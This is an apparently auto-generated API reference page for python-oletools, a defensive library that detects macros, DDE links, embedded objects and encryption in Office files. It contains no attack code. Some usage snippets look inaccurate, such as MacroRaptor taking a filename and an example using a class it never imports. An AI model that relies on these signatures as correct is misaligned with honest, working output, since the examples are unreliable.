3. For potentially malicious samples, use encrypted zip files
4. Use `testdata_reader.read_encrypted()` or `testdata_reader.decrypt_sample()` to access encrypted samples
5. Run tests with `python setup.py test` to ensure cross-platform compatibility

Sources: [tests/rtfobj/test_is_rtf.py](), [tests/rtfobj/test_issue_185.py]()

---

# Page: API Reference

# API Reference

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [oletools/common/io_encoding.py](oletools/common/io_encoding.py)
- [oletools/crypto.py](oletools/crypto.py)
- [oletools/ezhexviewer.py](oletools/ezhexviewer.py)
- [oletools/mraptor_milter.py](oletools/mraptor_milter.py)
- [oletools/msodde.py](oletools/msodde.py)
- [oletools/olebrowse.py](oletools/olebrowse.py)
- [oletools/oleid.py](oletools/oleid.py)
- [oletools/olemeta.py](oletools/olemeta.py)
- [oletools/oleobj.py](oletools/oleobj.py)
- [oletools/oletimes.py](oletools/oletimes.py)
- [oletools/olevba.py](oletools/olevba.py)
- [oletools/olevba3.py](oletools/olevba3.py)
- [oletools/ooxml.py](oletools/ooxml.py)
- [oletools/ppt_parser.py](oletools/ppt_parser.py)
- [oletools/ppt_record_parser.py](oletools/ppt_record_parser.py)
- [oletools/pyxswf.py](oletools/pyxswf.py)
- [oletools/record_base.py](oletools/record_base.py)
- [oletools/rtfobj.py](oletools/rtfobj.py)
- [oletools/xls_parser.py](oletools/xls_parser.py)
- [requirements.txt](requirements.txt)
- [setup.py](setup.py)
- [tests/ooxml/test_zip_sub_file.py](tests/ooxml/test_zip_sub_file.py)

</details>



This document provides detailed information about the programmatic interfaces available in the python-oletools package. It covers the core API components, key classes, and methods that developers can use to analyze Microsoft Office files for security purposes, extract content, and detect potential malicious features such as macros and embedded objects.

The API Reference is intended for developers who want to integrate oletools functionality into their own Python applications rather than using the command-line tools. For information about command-line usage of oletools, see [Contributing to oletools](#1.2).

## Core API Components Overview

```mermaid
classDiagram
    class "olevba" {
        +VBA_Parser
        +detect_vba_macros()
        +scan_vba()
    }
    
    class "oleid" {
        +OleID
        +check_indicators()
    }
    
    class "mraptor" {
        +MacroRaptor
        +detect_suspicious_code()
    }
    
    class "msodde" {
        +process_file()
        +field_is_blacklisted()
    }
    
    class "rtfobj" {
        +RtfObject
        +RtfObjParser
    }
    
    class "oleobj" {
        +OleNativeStream
        +OleObject
        +find_external_relationships()
    }
    
    class "crypto" {
        +is_encrypted()
        +decrypt()
    }
    
    class "ooxml" {
        +XmlParser
        +is_ooxml()
    }
    
    class "ftguess" {
        +FileTypeGuesser
        +get_type()
    }
    
    "mraptor" --> "olevba": uses
    "oleid" --> "olevba": uses
    "oleid" --> "ftguess": uses
    "oleid" --> "crypto": uses
    "msodde" --> "ooxml": uses
    "oleobj" --> "ooxml": uses
```

Sources: [oletools/olevba.py:1-404], [oletools/oleid.py:1-185], [oletools/mraptor_milter.py:1-50], [oletools/msodde.py:1-100], [oletools/rtfobj.py:1-100], [oletools/oleobj.py:1-100], [oletools/crypto.py:1-80], [oletools/ooxml.py:1-60], [setup.py:270-293]

## Main API Classes and Their Relationships

```mermaid
flowchart TD
    subgraph "File Analysis"
        VBA_Parser["VBA_Parser\n(Extract and analyze VBA macros)"]
        OleID["OleID\n(Security indicators)"]
        MacroRaptor["MacroRaptor\n(Detect malicious macros)"]
    end
    
    subgraph "Object Extraction"
        RtfObjParser["RtfObjParser\n(Parse RTF objects)"]
        OleNativeStream["OleNativeStream\n(OLE native stream parser)"]
        OleObject["OleObject\n(OLE object parser)"]
    end
    
    subgraph "Parsing Support"
        XmlParser["XmlParser\n(Parse OOXML)"]
        FileTypeGuesser["FileTypeGuesser\n(Detect file type)"]
        XlsFile["XlsFile\n(Parse Excel files)"]
        PptFile["PptFile\n(Parse PowerPoint files)"]
    end
    
    VBA_Parser -->|uses| XmlParser
    OleID -->|uses| VBA_Parser
    OleID -->|uses| FileTypeGuesser
    MacroRaptor -->|analyzes output from| VBA_Parser
    XlsFile -->|extends| OleRecordFile["OleRecordFile"]
    PptFile -->|extends| OleRecordFile
```

Sources: [oletools/olevba.py:359-492], [oletools/oleid.py:208-305], [oletools/rtfobj.py:392-480], [oletools/oleobj.py:351-446], [oletools/ooxml.py:238-350], [oletools/ftguess.py], [oletools/xls_parser.py:134-146], [oletools/ppt_record_parser.py:133-155], [oletools/record_base.py:133-183]

## Core Analysis Tools

### olevba - VBA Macro Analysis

The `olevba` module provides tools to detect, extract and analyze VBA macros from Microsoft Office documents.

#### VBA_Parser Class

This is the main class for parsing VBA macros from Office documents:

```python
from oletools.olevba import VBA_Parser

# Create a parser
vba_parser = VBA_Parser('path/to/document.doc')

# Check if VBA macros are present
if vba_parser.detect_vba_macros():
    # Get all VBA macro code as a single string
    vba_code = vba_parser.get_vba_code_all_modules()
    
    # Get results of VBA macro analysis
    results = vba_parser.analyze_macros()
    
    # Get all macro details (code and analysis)
    all_macros = vba_parser.get_all_macros()

# Always close the parser when done
vba_parser.close()
```

Key methods of `VBA_Parser`:

- `detect_vba_macros()`: Returns True if VBA macros are detected.
- `get_vba_code_all_modules()`: Returns all VBA code as a single string.
- `analyze_macros()`: Analyzes VBA code to detect suspicious patterns.
- `get_all_macros()`: Returns a list of all macro code and analysis results.
- `scan_vba()`: Scans VBA code for suspicious patterns, returns list of results.

The `VBA_Parser` supports multiple file formats, including:
- Word 97-2003 (.doc, .dot), Word 2007+ (.docm, .dotm)
- Excel 97-2003 (.xls), Excel 2007+ (.xlsm, .xlsb)
- PowerPoint 97-2003 (.ppt), PowerPoint 2007+ (.pptm, .ppsm)
- Word/PowerPoint 2007+ XML (Flat OPC)
- Word 2003 XML (.xml)
- MHTML files (.mht)
- SLK files (.slk)

Sources: [oletools/olevba.py:359-492], [oletools/olevba.py:1-50]

### oleid - Security Indicators Analysis

The `oleid` module helps identify security characteristics of OLE files, such as macros, Flash objects, and more.

#### OleID Class

```python
from oletools.oleid import OleID

# Create an OleID object
oleid = OleID('path/to/document.doc')

# Check the file for security indicators
indicators = oleid.check()

# Access individual indicators
for indicator in indicators:
    print(f"{indicator.name}: {indicator.value} - {indicator.description}")
    
# Get a specific indicator
encrypted = oleid.get_indicator('encrypted')
if encrypted and encrypted.value:
    print("Document is encrypted")
```

Key methods of `OleID`:

- `check()`: Runs all checks and returns a list of `Indicator` objects.
- `get_indicator(indicator_id)`: Returns a specific indicator by its ID.
- `check_macros()`: Checks for the presence of macros.
- `check_encrypted()`: Checks if the file is encrypted.
- `check_external_relationships()`: Checks for external links.

Sources: [oletools/oleid.py:208-305], [oletools/oleid.py:185-207]

### mraptor - Malicious Macro Detection

The `mraptor` module is specialized for detecting suspicious and potentially malicious VBA macros.

```python
from oletools.mraptor import MacroRaptor

# Create a MacroRaptor analyzer
mraptor = MacroRaptor('path/to/document.doc')

# Analyze the file
mraptor.scan()

# Check results
if mraptor.suspicious:
    print("Suspicious macro behavior detected")
```

Sources: [oletools/mraptor.py]

### msodde - DDE Link Analysis

The `msodde` module detects Dynamic Data Exchange (DDE) links in MS Office files, which can be used in malicious documents.

```python
from oletools.msodde import process_file

# Process a file to find DDE links
dde_links = process_file('path/to/document.doc')

# Output will contain any DDE links found in the document
if dde_links:
    print(f"DDE links found: {dde_links}")
```

The `process_file` function can also accept additional parameters like passwords for encrypted files and filtering options for the fields.

Sources: [oletools/msodde.py:295-644], [oletools/msodde.py:1-100]

### rtfobj - RTF Object Extraction

The `rtfobj` module is used to extract embedded objects from RTF documents.

```python
from oletools.rtfobj import RtfObjParser

# Create a parser
rtf_parser = RtfObjParser('path/to/document.rtf')

# Parse the file
rtf_parser.parse()

# Access extracted objects
for rtf_object in rtf_parser.objects:
    print(f"Object format: {rtf_object.format}")
    print(f"Object size: {rtf_object.size}")
    
    # Save the object to a file
    with open(f'object_{rtf_object.index}.bin', 'wb') as f:
        f.write(rtf_object.rawdata)
```

Sources: [oletools/rtfobj.py:392-480], [oletools/rtfobj.py:180-347]

### oleobj - OLE Object Extraction

The `oleobj` module extracts embedded objects from OLE files.

```python
from oletools.oleobj import OleObject, OleNativeStream

# Parse an OLE object
with open('path/to/ole_object.bin', 'rb') as f:
    data = f.read()
    ole_obj = OleObject(data)
    
    print(f"Class name: {ole_obj.class_name}")
    print(f"Format ID: {ole_obj.format_id}")

# For extracting OLE native streams
with open('path/to/ole_stream.bin', 'rb') as f:
    data = f.read()
    native_stream = OleNativeStream(data)
    
    print(f"Filename: {native_stream.filename}")
    print(f"Source path: {native_stream.src_path}")
```

Sources: [oletools/oleobj.py:351-446], [oletools/oleobj.py:101-350]

## Utility Libraries

### crypto - Office File Encryption Support

The `crypto` module provides functions to detect and decrypt encrypted Office documents.

```python
from oletools.crypto import is_encrypted, decrypt

# Check if a file is encrypted
if is_encrypted('path/to/document.doc'):
    print("File is encrypted")
    
    # Try to decrypt the file with a password
    decrypted_file = decrypt('path/to/document.doc', ['password1', 'password2'])
    
    if decrypted_file:
        print(f"File decrypted, saved to {decrypted_file}")
    else:
        print("Decryption failed")
```

Key functions:

- `is_encrypted(filename)`: Returns True if the file is encrypted.
- `decrypt(filename, passwords)`: Attempts to decrypt the file with the given passwords.

Sources: [oletools/crypto.py:1-228], [oletools/crypto.py:141-229]

### ooxml - OpenXML Parsing

The `ooxml` module handles OpenXML files (docx, xlsx, pptx).

```python
from oletools.ooxml import XmlParser, is_ooxml, get_type

# Check if file is an OpenXML file
if is_ooxml('path/to/document.docx'):
    # Get the document type
    doctype = get_type('path/to/document.docx')
    print(f"Document type: {doctype}")
    
    # Parse XML content
    parser = XmlParser('path/to/document.docx')
    for subfile, elem, depth in parser.iter_xml():
        print(f"Found XML element in {subfile}")
```

Key classes and functions:

- `XmlParser`: Class to parse XML content from OpenXML files.
- `is_ooxml(filename)`: Returns True if the file is an OpenXML file.
- `get_type(filename)`: Returns the type of the OpenXML file.

Sources: [oletools/ooxml.py:170-218], [oletools/ooxml.py:238-350]

### ftguess - File Type Detection

The `ftguess` module helps determine the type of a file.

```python
from oletools.ftguess import FileTypeGuesser

# Create a guesser
guesser = FileTypeGuesser('path/to/file')

# Get the file type
print(f"File type: {guesser.ftype.longname}")
print(f"Container type: {guesser.container}")
```

Sources: [oletools/ftguess.py]

## Record-Based File Parsing

### Base Classes for Record-Based Formats

`record_base.py` provides base classes for parsing record-based OLE file formats like Excel and PowerPoint.

```python
from oletools.record_base import OleRecordFile, OleRecordStream

# Create a custom parser by extending OleRecordFile
class MyCustomParser(OleRecordFile):
    @classmethod
    def stream_class_for_name(cls, stream_name):
        # Implement custom stream class selection
        return MyCustomStream

# Create a custom stream parser by extending OleRecordStream
class MyCustomStream(OleRecordStream):
    def read_record_head(self):
        # Implement custom record header parsing
        pass
```

Sources: [oletools/record_base.py:133-183], [oletools/record_base.py:184-201]

### xls_parser - Excel File Parsing

The `xls_parser` module provides classes for parsing Excel files.

```python
from oletools.xls_parser import XlsFile, is_xls

# Check if a file is an Excel file
if is_xls('path/to/file.xls'):
    # Parse the Excel file
    with XlsFile('path/to/file.xls') as xls:
        # Iterate through streams
        for stream in xls.iter_streams():
            if isinstance(stream, WorkbookStream):
                # Iterate through records in the workbook
                for record in stream.iter_records():
                    print(f"Record type: {record.rec_type}")
```

Sources: [oletools/xls_parser.py:134-146], [oletools/xls_parser.py:81-103]

### ppt_record_parser - PowerPoint File Parsing

The `ppt_record_parser` module provides classes for parsing PowerPoint files.

```python
from oletools.ppt_record_parser import PptFile, is_ppt

# Check if a file is a PowerPoint file
if is_ppt('path/to/file.ppt'):
    # Parse the PowerPoint file
    with PptFile('path/to/file.ppt') as ppt:
        # Iterate through streams
        for stream in ppt.iter_streams():
            # Iterate through records
            for record in stream.iter_records():
                print(f"Record type: {record.rec_type}")
```

Sources: [oletools/ppt_record_parser.py:133-155], [oletools/ppt_record_parser.py:156-182]

## Metadata Extraction

### olemeta - OLE Metadata Extraction

The `olemeta` module extracts standard properties from OLE files.

```python
import olefile
from oletools.olemeta import process_ole

# Open an OLE file
ole = olefile.OleFile('path/to/document.doc')

# Process and display metadata
process_ole(ole)

# Close the file
ole.close()
```

Sources: [oletools/olemeta.py:87-103]

### oletimes - OLE Timestamps Extraction

The `oletimes` module extracts creation and modification times from OLE files.

```python
import olefile
from oletools.oletimes import process_ole

# Open an OLE file
ole = olefile.OleFile('path/to/document.doc')

# Process and display timestamps
process_ole(ole)

# Close the file
ole.close()
```

Sources: [oletools/oletimes.py]

## Integration Examples

### Using Multiple Components Together

This example demonstrates how to check a file for various malicious indicators:

```python
from oletools.oleid import OleID
from oletools.olevba import VBA_Parser
from oletools.mraptor import MacroRaptor
from oletools.crypto import is_encrypted, decrypt

def analyze_file(filename, passwords=None):
    # First check if the file is encrypted
    if is_encrypted(filename):
        if not passwords:
            print(f"File {filename} is encrypted but no passwords provided")
            return
        
        # Try to decrypt the file
        decrypted_file = decrypt(filename, passwords)
        if decrypted_file:
            print(f"File decrypted to {decrypted_file}")
            # Analyze the decrypted file instead
            filename = decrypted_file
        else:
            print("Decryption failed")
            return
    
    # Run oleid checks
    oleid = OleID(filename)
    indicators = oleid.check()
    
    # Print all indicators
    print("Security Indicators:")
    for indicator in indicators:
        print(f"  {indicator.name}: {indicator.value}")
    
    # If macros are present, analyze them
    has_macros = oleid.get_indicator('vba_macros')
    if has_macros and has_macros.value:
        # Extract and analyze macros
        vba_parser = VBA_Parser(filename)
        
        print("\nVBA Macros found:")
        for (filename, stream_path, vba_filename, vba_code) in vba_parser.extract_macros():
            print(f"  - {vba_filename} in {filename} - {stream_path}")
        
        # Scan for suspicious patterns
        results = vba_parser.analyze_macros()
        if results:
            print("\nSuspicious patterns:")
            for kw_type, keyword, description in results:
                print(f"  - {kw_type}: {keyword} - {description}")
        
        # Use MacroRaptor for more detailed analysis
        mraptor = MacroRaptor(filename)
        mraptor.scan()
        if mraptor.suspicious:
            print("\nWARNING: Potentially malicious macro detected!")
        
        vba_parser.close()
```

This combined approach allows for a more comprehensive analysis of Office documents, first checking for encryption, then looking for various security indicators, and finally performing a detailed analysis of any VBA macros.

Sources: [oletools/oleid.py:208-305], [oletools/olevba.py:359-492], [oletools/crypto.py:141-229]

## Error Handling

The oletools package defines several exceptions that you should handle in your code:

```python
from oletools.common.errors import CryptoErrorBase, WrongEncryptionPassword
from oletools.olevba import FileOpenError, ProcessingError
from oletools.ooxml import BadOOXML

try:
    # Your code that uses oletools
    pass
except FileOpenError as e:
    print(f"Could not open file: {e}")
except ProcessingError as e:
    print(f"Error processing file: {e}")
except WrongEncryptionPassword as e:
    print(f"Wrong password for encrypted file: {e}")
except CryptoErrorBase as e:
    print(f"Crypto-related error: {e}")
except BadOOXML as e:
    print(f"Error parsing OOXML: {e}")
except Exception as e:
    print(f"Unexpected error: {e}")
```

Sources: [oletools/olevba.py:452-523], [oletools/crypto.py:126-139], [oletools/ooxml.py:60-85]

## Command-Line Entry Points

While this document focuses on the programmatic API, it's worth noting that many oletools components can be used both as a library and as command-line tools. The following entry points are defined in `setup.py`:

| Entry Point | Module |
|-------------|--------|
| ezhexviewer | oletools.ezhexviewer |
| ftguess | oletools.ftguess |
| mraptor | oletools.mraptor |
| msodde | oletools.msodde |
| olebrowse | oletools.olebrowse |
| oledir | oletools.oledir |
| oleid | oletools.oleid |
| olemap | oletools.olemap |
| olemeta | oletools.olemeta |
| oletimes | oletools.oletimes |
| olevba | oletools.olevba |
| pyxswf | oletools.pyxswf |
| rtfobj | oletools.rtfobj |
| oleobj | oletools.oleobj |

Sources: [setup.py:270-293]

## Dependencies

The oletools package has the following dependencies:

- pyparsing >= 2.1.0, < 4
- olefile >= 0.46
- easygui
- colorclass
- msoffcrypto-tool (with platform restrictions)
- pcodedmp >= 1.2.5

Optional dependencies (installed with `pip install -U oletools[full]`):
- XLMMacroDeobfuscator

Sources: [setup.py:325-349], [requirements.txt:1-6]